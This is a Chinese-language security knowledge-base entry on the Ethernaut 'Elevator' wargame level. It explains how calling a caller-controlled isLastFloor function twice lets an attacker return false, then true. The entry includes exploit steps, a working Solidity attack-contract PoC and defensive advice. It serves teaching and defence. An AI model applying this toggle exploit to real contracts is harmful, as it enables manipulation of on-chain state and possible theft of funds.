---
id: blockchain-solidity-elevator-double-call-toggle-toctou
title: isLastFloor 两次调用返回不同值：攻击合约按内部状态取反，先返回 false 进分支再返回 true 置 top
type: scenario
domain: blockchain
path: blockchain/solidity
technique: external-call-double-call-toggle-toctou
aliases:
- Ethernaut Elevator
- isLastFloor 两次调用
- 外部调用结果不一致
- 取反绕过判断
- building 接口
tags:
- blockchain
- solidity
- evm
- ethernaut
- toctou
- external-call
- logic-flaw
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-16'
verification:
  verified_by: verifier-V836
  verified_at: '2026-11-16T00:02:52+08:00'
  notes: 已对照原文逐项核对（合约代码、触发条件、PoC 与关卡目标一致）；未在真实链上复现，PoC 为原文控制台操作的等价攻击合约版
---

## 一句话结论

`Elevator.goTo()` 在同一次调用里两次调用 `Building(msg.sender).isLastFloor(...)`：第一次取反用于 `if (!isLastFloor(_floor))` 判断，第二次的结果直接赋给 `top`；攻击合约让该函数每次调用都取反内部状态，第一次返回 false、第二次返回 true，从而进入分支并让 `top = true`。

## 原理

- `Building(msg.sender)` 把调用者当作实现接口的外部合约，`isLastFloor` 的行为完全由攻击合约控制。
- 第一次调用返回 false → `!false = true` 进入 if；第二次调用返回 true → `top = true`。两次调用之间攻击合约改变内部状态（`x = !x`），返回值不一致。
- 根因是「对不可信外部合约的同一判断函数调用两次并假设结果一致」，属于 TOCTOU/外部调用信任问题；与重入不同，这里不需要在状态更新窗口中写目标状态。

## 触发条件

- 目标合约把 `msg.sender` 或用户传入地址当作接口实现并多次调用同一函数。
- 两次调用结果分别用于分支判断与最终赋值/结算。
- 攻击者能控制被调函数的返回值且可在两次调用间改变状态。

## 利用步骤

1. 部署攻击合约，实现 `isLastFloor(uint)`：`x = !x; return x;`，初始 `x = true`。
2. 攻击合约调用 `elevator.goTo(2)`。
3. 目标第一次调用返回 false 进入 if，第二次调用返回 true，`top = true` 通关。

## PoC

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

interface IElevator { function goTo(uint _floor) external; }

contract Attack {
    bool x = true;
    IElevator elevator;

    function isLastFloor(uint) external returns (bool) {
        x = !x;
        return x;
    }

    function exploit(address _addr) public {
        elevator = IElevator(_addr);
        elevator.goTo(2);
    }
}
```

## 变体与关联

- 变体：报价/预言机函数两次调用返回不同值（Ethernaut Shop），把价格判断与结算分开；见 [[blockchain-solidity-shop-view-price-double-call-toctou]]。
- 变体：`view`/`pure` 函数仍可读取外部状态并返回不同值，`STATICCALL` 不等于确定性。

## 检测与防御

- 一次调用只取一次值并缓存到局部变量；比较两次结果不一致则 revert。
- 使用可信预言机并对结算价做二次校验；不要信任调用者自建合约的返回值。
